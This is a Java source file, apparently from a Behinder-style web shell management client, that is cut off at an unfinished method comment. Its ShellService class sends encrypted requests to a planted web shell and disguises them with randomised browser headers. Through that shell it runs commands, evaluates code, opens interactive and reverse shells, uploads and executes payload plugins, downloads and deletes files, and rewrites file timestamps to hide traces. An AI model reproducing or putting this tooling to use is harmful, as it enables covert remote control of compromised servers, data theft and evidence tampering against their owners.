package com.feishu.client.core;

import com.unboundid.util.StaticUtils;
import java.io.FileOutputStream;
import java.lang.reflect.InvocationTargetException;
import java.net.URL;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashMap;
import java.util.HashSet;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import java.util.Set;
import javafx.application.Platform;
import javafx.scene.control.Alert;
import javafx.stage.Window;
import javax.crypto.IllegalBlockSizeException;
import com.feishu.client.entity.BShell;
import com.feishu.client.entity.DecryptException;
import com.feishu.client.service.OfflineHelper;
import com.feishu.client.utils.Utils;
import org.json.JSONObject;

/**
 * 提供Shell相关服务能力。
 */
public class ShellService implements IShellService {
    public String currentUrl;
    public String currentPassword;
    public String currentKey;
    public String currentType;
    public String childType;
    public String effectType;
    public Map<String, String> currentHeaders;
    public Map<String, Map<String, String>> scriptHeaders;
    public int encryptType;
    private int compareMode;
    public int beginIndex;
    public int endIndex;
    public byte[] prefixBytes;
    public byte[] suffixBytes;
    public JSONObject shellEntity;
    public static int BUFFSIZE = 46080;
    public static Map<String, Object> currentProxy;
    private boolean needTransfer;
    private BShell currentBShell;
    private JSONObject effectShellEntity;
    private OfflineHelper offlineHelper;
    private String sessionId;
    private ICrypt cryptor;
    private List<Map<String, Object>> childList;
    private List<JSONObject> shellChains;

    @Override // com.feishu.client.core.IShellService
    public ICrypt getCryptor() {
        return this.cryptor;
    }

    @Override // com.feishu.client.core.IShellService
    public List<Map<String, Object>> getChildList() {
        return this.childList;
    }

    @Override // com.feishu.client.core.IShellService
    public void setChildList(List<Map<String, Object>> childList) {
        this.childList = childList;
    }

    @Override // com.feishu.client.core.IShellService
    public JSONObject getEffectShellEntity() {
        return this.effectShellEntity;
    }

    /**
     * 获取 getCryptor 相关数据或状态。
     *
     * @param transProtocolId transProtocolId 参数
     * @return 处理后的结果数据
     */
    private ICrypt getCryptor(int transProtocolId) {
        ICrypt cryptor = null;
        if (transProtocolId >= 0) {
            try {
                cryptor = new CustomCryptor(transProtocolId, Utils.getKey("rebeyond"));
                cryptor.getDecodeClsBytes();
            } catch (Exception e) {
                e.printStackTrace();
            }
        } else {
            try {
                cryptor = new LegacyCryptor(this.effectType, this.encryptType, this.currentKey);
            } catch (Exception e2) {
                e2.printStackTrace();
            }
        }
        return cryptor;
    }

    /**
     * 初始化 init 相关数据或状态。
     *
     */
    private void init() {
        if (this.effectType.equals("aspx")) {
            this.sessionId = Utils.getRandomAlpha(16);
        }
    }

    public ShellService(JSONObject shellEntity) throws Exception {
        this.encryptType = Constants.ENCRYPT_TYPE_AES;
        this.compareMode = 0;
        this.beginIndex = 0;
        this.endIndex = 0;
        this.needTransfer = false;
        this.shellChains = new ArrayList();
        this.shellEntity = shellEntity;
        this.effectShellEntity = shellEntity;
        this.currentUrl = shellEntity.getString("url");
        this.currentType = shellEntity.getString("type");
        this.currentPassword = shellEntity.getString("password");
        this.currentKey = Utils.getKey(this.currentPassword);
        this.currentHeaders = new HashMap();
        this.effectType = this.currentType;
        this.cryptor = getCryptor(shellEntity.getInt("transProtocolId"));
        try {
            this.offlineHelper = new OfflineHelper(shellEntity.getInt("id"));
        } catch (Exception e) {
            System.out.println("离线模块初始化失败：" + e.getMessage());
        }
        init();
        initHeaders();
        mergeHeaders(this.currentHeaders, shellEntity.optString("headers", ""));
    }

    public ShellService(JSONObject shellEntity, List<Map<String, Object>> childList) throws Exception {
        this.encryptType = Constants.ENCRYPT_TYPE_AES;
        this.compareMode = 0;
        this.beginIndex = 0;
        this.endIndex = 0;
        this.needTransfer = false;
        this.shellChains = new ArrayList();
        this.shellEntity = shellEntity;
        this.currentUrl = shellEntity.getString("url");
        this.currentType = shellEntity.getString("type");
        this.currentPassword = shellEntity.getString("password");
        this.currentHeaders = new HashMap();
        this.needTransfer = true;
        this.childList = childList;
        this.shellChains.add(shellEntity);
        for (Map<String, Object> childObj : childList) {
            JSONObject childShellEntity = (JSONObject) childObj.get("childShellEntity");
            this.shellChains.add(childShellEntity);
            String scriptType = childShellEntity.getString("type");
            this.scriptHeaders = new HashMap();
            Map<String, String> scriptHeader = new HashMap<>();
            initHeardersByType(scriptType, scriptHeader);
            this.scriptHeaders.put(scriptType, scriptHeader);
        }
        this.effectShellEntity = (JSONObject) ((Map) Utils.getLastOfList(childList)).get("childShellEntity");
        this.effectType = this.effectShellEntity.getString("type");
        this.currentBShell = (BShell) this.effectShellEntity.get("bShell");
        this.cryptor = getCryptor(shellEntity.getInt("transProtocolId"));
        this.offlineHelper = new OfflineHelper(shellEntity.getInt("id"));
        init();
        initHeaders();
        mergeHeaders(this.currentHeaders, shellEntity.optString("headers", ""));
    }

    /**
     * 初始化 initHeardersByType 相关数据或状态。
     *
     * @param type type 参数
     * @param headers headers 参数
     */
    private void initHeardersByType(String type, Map<String, String> headers) {
        if (type.equals("php")) {
            headers.put("Content-type", "application/x-www-form-urlencoded");
        } else if (type.equals("aspx")) {
            headers.put("Content-Type", AppConstants.BINARY_CONTENT_TYPE);
        } else if (type.equals("jsp")) {
        }
        initHeardersCommon(type, headers);
    }

    /**
     * 初始化 initHeardersCommon 相关数据或状态。
     *
     * @param type type 参数
     * @param headers headers 参数
     */
    private void initHeardersCommon(String type, Map<String, String> headers) {
        headers.put("Accept", getCurrentAccept());
        headers.put("Accept-Language", "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7");
        headers.put("User-Agent", getCurrentUserAgent());
        if (headers.get("User-Agent").toLowerCase().indexOf("firefox") >= 0) {
        }
        headers.put("Referer", getReferer());
    }

    /**
     * 初始化 initHeaders 相关数据或状态。
     *
     */
    private void initHeaders() {
        initHeardersByType(this.currentType, this.currentHeaders);
    }

    /**
     * 获取 getReferer 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    private String getReferer() {
        try {
            URL u = new URL(this.effectShellEntity.getString("url"));
            String oldPath = u.getPath();
            String newPath = "";
            String ext = oldPath.substring(oldPath.lastIndexOf(AppConstants.PACKAGE_SEPARATOR));
            String[] parts = oldPath.substring(0, oldPath.lastIndexOf(AppConstants.PACKAGE_SEPARATOR)).split("/");
            for (int i = 0; i < parts.length; i++) {
                if (parts[i].length() != 0) {
                    if (new Random().nextBoolean()) {
                        int randomNum = new Random().nextInt(parts[i].length());
                        if (randomNum == 0) {
                            randomNum = 4;
                        }
                        String randStr = new Random().nextBoolean() ? Utils.getRandomString(randomNum).toLowerCase() : Utils.getRandomString(randomNum).toUpperCase();
                        newPath = newPath + "/" + randStr;
                    } else {
                        newPath = newPath + "/" + parts[i];
                    }
                }
            }
            String refer = this.currentUrl.replace(u.getPath(), newPath + ext);
            return refer;
        } catch (Exception e) {
            return this.currentUrl;
        }
    }

    /**
     * 获取 getCurrentUserAgent 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    private String getCurrentUserAgent() {
        int uaIndex = new Random().nextInt(Constants.userAgents.length - 1);
        String currentUserAgent = Constants.userAgents[uaIndex];
        return currentUserAgent;
    }

    /**
     * 获取 getCurrentAccept 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    private String getCurrentAccept() {
        int acIndex = new Random().nextInt(Constants.accepts.length - 1);
        String currentAccept = Constants.accepts[acIndex];
        return currentAccept;
    }

    @Override // com.feishu.client.core.IShellService
    public void setProxy(Map<String, Object> proxy) {
        currentProxy = proxy;
    }

    @Override // com.feishu.client.core.IShellService
    public Map<String, Object> getProxy(Map<String, Object> proxy) {
        return currentProxy;
    }

    @Override // com.feishu.client.core.IShellService
    public JSONObject getShellEntity() {
        return this.shellEntity;
    }

    /**
     * 处理 mergeCookie 业务逻辑。
     *
     * @param headers headers 参数
     * @param cookie cookie 参数
     */
    private void mergeCookie(Map<String, String> headers, String cookie) {
        List<String> newCookies = new ArrayList<>();
        String[] cookiePairs = cookie.split(AppConstants.SEMICOLON);
        for (int i = 0; i < cookiePairs.length; i++) {
            Set<String> cookiePropertyList = new HashSet<>(Arrays.asList(Constants.cookieProperty));
            String[] cookiePair = cookiePairs[i].split("=");
            if (cookiePair.length > 1) {
                String cookieKey = cookiePair[0];
                if (!cookiePropertyList.contains(cookieKey.toLowerCase().trim())) {
                    newCookies.add(cookiePairs[i]);
                }
            }
        }
        String newCookiesString = String.join(AppConstants.SEMICOLON, newCookies);
        if (headers.containsKey("Cookie")) {
            String userCookie = headers.get("Cookie");
            headers.put("Cookie", userCookie + AppConstants.SEMICOLON + newCookiesString);
        } else {
            headers.put("Cookie", newCookiesString);
        }
    }

    /**
     * 处理 mergeHeaders 业务逻辑。
     *
     * @param headers headers 参数
     * @param headerTxt headerTxt 参数
     */
    private void mergeHeaders(Map<String, String> headers, String headerTxt) {
        for (String line : headerTxt.split(StaticUtils.EOL_LF)) {
            int semiIndex = line.indexOf(":");
            if (semiIndex > 0) {
                String key = line.substring(0, semiIndex);
                String key2 = formatHeaderName(key);
                String value = line.substring(semiIndex + 1);
                if (!value.equals("")) {
                    headers.put(key2, value);
                }
            }
        }
    }

    /**
     * 处理 formatHeaderName 业务逻辑。
     *
     * @param beforeName beforeName 参数
     * @return 处理后的结果数据
     */
    private String formatHeaderName(String beforeName) {
        String afterName = "";
        for (String element : beforeName.split(AppConstants.HYPHEN)) {
            afterName = afterName + ((element.charAt(0) + "").toUpperCase() + element.substring(1).toLowerCase()) + AppConstants.HYPHEN;
        }
        if (afterName.length() - beforeName.length() == 1 && afterName.endsWith(AppConstants.HYPHEN)) {
            afterName = afterName.substring(0, afterName.length() - 1);
        }
        return afterName;
    }

    /**
     * 处理 doConnect 业务逻辑。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public boolean doConnect() throws Exception {
        JSONObject obj;
        boolean result = false;
        int randStringLength = new SecureRandom().nextInt(3000);
        String content = Utils.getRandomString(randStringLength);
        try {
            obj = echo(content);
        } catch (DecryptException e) {
            if (this.effectType.equals("php") && !this.cryptor.isCustomized()) {
                this.encryptType = Constants.ENCRYPT_TYPE_XOR;
                this.cryptor = getCryptor(-1);
                obj = echo(content);
            } else {
                throw e;
            }
        }
        if (obj.getString("msg").equals(content)) {
            result = true;
        }
        return result;
    }

    /**
     * 处理 evalWithTransProtocol 业务逻辑。
     *
     * @param sourceCode sourceCode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public String evalWithTransProtocol(String sourceCode) throws Exception {
        byte[] payload;
        if (this.effectType.equals("jsp")) {
            payload = Utils.getClassFromSourceCode(sourceCode);
        } else {
            payload = sourceCode.getBytes();
        }
        byte[] data = Utils.getEvalDataWithTransprotocol(this.cryptor, this.currentKey, this.effectType, payload);
        Map<String, Object> resultObj = doRequestAndParse(data);
        byte[] resData = (byte[]) resultObj.get("data");
        String result = new String(resData);
        Map<String, String> params = new HashMap<>();
        params.put("sourceCode", sourceCode);
        JSONObject evalResult = new JSONObject();
        evalResult.put("msg", result);
        evalResult.put("status", "success");
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, evalResult);
        return result;
    }

    /**
     * 处理 eval 业务逻辑。
     *
     * @param sourceCode sourceCode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public String eval(String sourceCode) throws Exception {
        byte[] payload;
        if (this.effectType.equals("jsp")) {
            payload = Utils.getClassFromSourceCode(sourceCode);
            payload[7] = 49;
        } else {
            payload = sourceCode.getBytes();
        }
        byte[] data = Utils.getEvalData(this.cryptor, this.effectType, payload);
        Map<String, Object> resultObj = doRequestAndParse(data);
        byte[] resData = (byte[]) resultObj.get("data");
        String result = new String(resData);
        Map<String, String> params = new HashMap<>();
        params.put("sourceCode", sourceCode);
        JSONObject evalResult = new JSONObject();
        evalResult.put("msg", result);
        evalResult.put("status", "success");
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, evalResult);
        return result;
    }

    /**
     * 运行 runCmd 相关数据或状态。
     *
     * @param cmd cmd 参数
     * @param path path 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject runCmd(String cmd, String path) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("cmd", cmd);
        params.put("path", path);
        JSONObject result = parseCommonAction("Cmd", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 创建 createBShell 相关数据或状态。
     *
     * @param target target 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject createBShell(String target) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", AppConstants.ACTION_CREATE);
        params.put("target", target);
        byte[] data = Utils.getData(this.currentKey, this.encryptType, "BShell", params, this.currentType);
        Map<String, Object> resultObj = Utils.requestAndParse(this.currentUrl, this.currentHeaders, data, this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes);
        byte[] resData = (byte[]) resultObj.get("data");
        String resultTxt = new String(Crypt.Decrypt(resData, this.currentKey, this.encryptType, this.currentType));
        JSONObject result = new JSONObject(new String(resultTxt.getBytes("UTF-8"), "UTF-8"));
        for (String key : result.keySet()) {
            result.put(key, new String(Base64.getDecoder().decode(result.getString(key)), "UTF-8"));
        }
        return result;
    }

    /**
     * 列出 listBShell 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject listBShell() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", AppConstants.ACTION_LIST);
        JSONObject result = parseCommonAction("BShell", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 列出 listReverseBShell 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject listReverseBShell() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "listReverse");
        JSONObject result = parseCommonAction("BShell", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 列出 listenBShell 相关数据或状态。
     *
     * @param listenPort listenPort 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject listenBShell(String listenPort) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "listen");
        params.put("listenPort", listenPort);
        JSONObject result = parseCommonAction("BShell", params);
        return result;
    }

    /**
     * 关闭 closeBShell 相关数据或状态。
     *
     * @param target target 参数
     * @param type type 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject closeBShell(String target, String type) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "close");
        params.put("target", target);
        params.put("type", type);
        JSONObject result = parseCommonAction("BShell", params);
        return result;
    }

    /**
     * 停止 stopReverseBShell 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject stopReverseBShell() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "stopReverse");
        JSONObject result = parseCommonAction("BShell", params);
        return result;
    }

    /**
     * 发送 sendBShellCommand 相关数据或状态。
     *
     * @param target target 参数
     * @param action action 参数
     * @param actionParams actionParams 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject sendBShellCommand(String target, String action, String actionParams) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", action);
        params.put("target", target);
        params.put("params", actionParams);
        JSONObject result = parseCommonAction("BShell", params);
        return result;
    }

    /**
     * 提交 submitPluginTask 相关数据或状态。
     *
     * @param taskID taskID 参数
     * @param payloadPath payloadPath 参数
     * @param pluginParams pluginParams 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject submitPluginTask(String taskID, String payloadPath, Map<String, String> pluginParams) throws Exception {
        JSONObject result;
        byte[] pluginData = Utils.getPluginData(this.currentKey, payloadPath, pluginParams, this.currentType);
        String payload = Base64.getEncoder().encodeToString(pluginData);
        Map<String, String> params = new HashMap<>();
        params.put("taskID", taskID);
        params.put("action", "submit");
        params.put("payload", payload);
        if (!this.effectType.equals("php")) {
            if (this.effectType.equals("jsp") && payload.length() > 65535) {
                int count = payload.length() / 65535;
                int remaining = payload.length() % 65535;
                for (int i = 0; i < count; i++) {
                    params.put("payload", payload.substring(i * 65535, (i * 65535) + 65535));
                    params.put("action", "append");
                    JSONObject result2 = parseCommonAction("Plugin", params);
                    if (!result2.getString("status").equals("success")) {
                        throw new Exception("插件上传失败。");
                    }
                }
                if (remaining > 0) {
                    params.put("payload", payload.substring(count * 65535, (count * 65535) + remaining));
                    params.put("action", "append");
                    JSONObject result3 = parseCommonAction("Plugin", params);
                    if (!result3.getString("status").equals("success")) {
                        throw new Exception("插件上传失败。");
                    }
                }
                params.put("action", "submit");
                params.put("payload", "");
                result = parseCommonAction("Plugin", params);
            } else {
                result = parseCommonAction("Plugin", params);
            }
        } else {
            String oldAcceptEncoding = "";
            if (this.currentHeaders.containsKey("Accept-Encoding")) {
                oldAcceptEncoding = this.currentHeaders.get("Accept-Encoding");
            }
            this.currentHeaders.put("Accept-Encoding", "identity");
            try {
                try {
                    result = parseCommonAction("Plugin", params);
                    if (!oldAcceptEncoding.equals("")) {
                        this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                    } else {
                        this.currentHeaders.remove("Accept-Encoding");
                    }
                } catch (Exception e) {
                    result = new JSONObject();
                    result.put("status", "success");
                    result.put("msg", "ok");
                    if (!oldAcceptEncoding.equals("")) {
                        this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                    } else {
                        this.currentHeaders.remove("Accept-Encoding");
                    }
                }
            } catch (Throwable th) {
                if (!oldAcceptEncoding.equals("")) {
                    this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                } else {
                    this.currentHeaders.remove("Accept-Encoding");
                }
                throw th;
            }
        }
        return result;
    }

    /**
     * 执行 execPluginTask 相关数据或状态。
     *
     * @param taskID taskID 参数
     * @param payloadPath payloadPath 参数
     * @param pluginParams pluginParams 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject execPluginTask(String taskID, String payloadPath, Map<String, String> pluginParams) throws Exception {
        byte[] pluginData = Utils.getPluginData(this.currentKey, payloadPath, pluginParams, this.currentType);
        Map<String, String> params = new HashMap<>();
        params.put("taskID", taskID);
        params.put("action", "exec");
        params.put("payload", Base64.getEncoder().encodeToString(pluginData));
        JSONObject result = parseCommonAction("Plugin", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 获取 getPluginTaskResult 相关数据或状态。
     *
     * @param taskID taskID 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject getPluginTaskResult(String taskID) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("taskID", taskID);
        params.put("action", "getResult");
        JSONObject result = parseCommonAction("Plugin", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 停止 stopPluginTask 相关数据或状态。
     *
     * @param taskID taskID 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject stopPluginTask(String taskID) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("taskID", taskID);
        params.put("action", "stop");
        JSONObject result = parseCommonAction("Plugin", params);
        return result;
    }

    /**
     * 加载 loadJar 相关数据或状态。
     *
     * @param libPath libPath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject loadJar(String libPath) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("libPath", libPath);
        JSONObject result = parseCommonAction("Loader", params);
        return result;
    }

    /**
     * 创建 createRealCMD 相关数据或状态。
     *
     * @param bashPath bashPath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject createRealCMD(String bashPath) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("type", AppConstants.ACTION_CREATE);
        params.put("bashPath", bashPath);
        if (this.currentType.equals("php")) {
            params.put("cmd", "");
        }
        params.put("whatever", Utils.getWhatever());
        JSONObject result = parseCommonAction("RealCMD", params);
        return result;
    }

    /**
     * 停止 stopRealCMD 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject stopRealCMD() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("type", "stop");
        if (this.currentType.equals("php")) {
            params.put("bashPath", "");
            params.put("cmd", "");
        }
        params.put("whatever", Utils.getWhatever());
        JSONObject result = parseCommonAction("RealCMD", params);
        return result;
    }

    /**
     * 读取 readRealCMD 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject readRealCMD() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("type", "read");
        if (this.currentType.equals("php")) {
            params.put("bashPath", "");
            params.put("cmd", "");
        }
        params.put("whatever", Utils.getWhatever());
        JSONObject result = parseCommonAction("RealCMD", params);
        return result;
    }

    /**
     * 写入 writeRealCMD 相关数据或状态。
     *
     * @param cmd cmd 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject writeRealCMD(String cmd) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("type", "write");
        if (this.currentType.equals("php")) {
            params.put("bashPath", "");
        }
        params.put("cmd", Base64.getEncoder().encodeToString(cmd.getBytes()));
        JSONObject result = parseCommonAction("RealCMD", params);
        return result;
    }

    /**
     * 列出 listFiles 相关数据或状态。
     *
     * @param path path 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject listFiles(String path) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", AppConstants.ACTION_LIST);
        params.put("path", path);
        JSONObject result = parseCommonAction("FileOperation", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 检查 checkFileHash 相关数据或状态。
     *
     * @param path path 参数
     * @param hash hash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject checkFileHash(String path, String hash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "check");
        params.put("path", path);
        params.put("hash", hash);
        JSONObject result = parseCommonAction("FileOperation", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 获取 getTimeStamp 相关数据或状态。
     *
     * @param path path 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject getTimeStamp(String path) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "getTimeStamp");
        params.put("path", path);
        JSONObject result = parseCommonAction("FileOperation", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 更新 updateTimeStamp 相关数据或状态。
     *
     * @param path path 参数
     * @param createTimeStamp createTimeStamp 参数
     * @param modifyTimeStamp modifyTimeStamp 参数
     * @param accessTimeStamp accessTimeStamp 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject updateTimeStamp(String path, String createTimeStamp, String modifyTimeStamp, String accessTimeStamp) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "updateTimeStamp");
        params.put("path", path);
        params.put("createTimeStamp", createTimeStamp);
        params.put("accessTimeStamp", accessTimeStamp);
        params.put("modifyTimeStamp", modifyTimeStamp);
        JSONObject result = parseCommonAction("FileOperation", params);
        return result;
    }

    /**
     * 更新 updateModifyTimeStamp 相关数据或状态。
     *
     * @param path path 参数
     * @param modifyTimeStamp modifyTimeStamp 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject updateModifyTimeStamp(String path, String modifyTimeStamp) throws Exception {
        return updateTimeStamp(path, "", modifyTimeStamp, "");
    }

    /**
     * 删除 deleteFile 相关数据或状态。
     *
     * @param path path 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject deleteFile(String path) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "delete");
        params.put("path", path);
        JSONObject result = parseCommonAction("FileOperation", params);
        return result;
    }

    /**
     * 处理 compress 业务逻辑。
     *
     * @param path path 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject compress(String path) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "compress");
        params.put("path", path);
        JSONObject result = parseCommonAction("FileOperation", params);
        return result;
    }

    /**
     * 处理 showFile 业务逻辑。
     *
     * @param path path 参数
     * @param charset charset 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject showFile(String path, String charset) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "show");
        params.put("path", path);
        if (this.currentType.equals("php")) {
            params.put("content", "");
        } else if (this.currentType.equals("asp")) {
        }
        if (charset != null) {
            params.put("charset", charset);
        }
        JSONObject result = parseCommonAction("FileOperation", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 检查 checkFileExist 相关数据或状态。
     *
     * @param path path 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject checkFileExist(String path) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "checkExist");
        params.put("path", path);
        JSONObject result = parseCommonAction("FileOperation", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 处理 renameFile 业务逻辑。
     *
     * @param oldName oldName 参数
     * @param newName newName 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject renameFile(String oldName, String newName) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "rename");
        params.put("path", oldName);
        if (this.currentType.equals("php")) {
            params.put("content", "");
            params.put("charset", "");
        }
        params.put("newPath", newName);
        JSONObject result = parseCommonAction("FileOperation", params);
        return result;
    }

    /**
     * 创建 createFile 相关数据或状态。
     *
     * @param fileName fileName 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject createFile(String fileName) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "createFile");
        params.put("path", fileName);
        JSONObject result = parseCommonAction("FileOperation", params);
        return result;
    }

    /**
     * 创建 createDirectory 相关数据或状态。
     *
     * @param dirName dirName 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject createDirectory(String dirName) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "createDirectory");
        params.put("path", dirName);
        JSONObject result = parseCommonAction("FileOperation", params);
        return result;
    }

    /**
     * 下载 downloadFile 相关数据或状态。
     *
     * @param remotePath remotePath 参数
     * @param localPath localPath 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public void downloadFile(String remotePath, String localPath) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "download");
        params.put("path", remotePath);
        byte[] data = Utils.getData(this.currentKey, this.encryptType, "FileOperation", params, this.currentType);
        byte[] fileContent = (byte[]) Utils.sendPostRequestBinary(this.currentUrl, this.currentHeaders, data).get("data");
        FileOutputStream fso = new FileOutputStream(localPath);
        fso.write(fileContent);
        fso.flush();
        fso.close();
    }

    /**
     * 执行 execSQL 相关数据或状态。
     *
     * @param type type 参数
     * @param host host 参数
     * @param port port 参数
     * @param user user 参数
     * @param pass pass 参数
     * @param database database 参数
     * @param sql sql 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
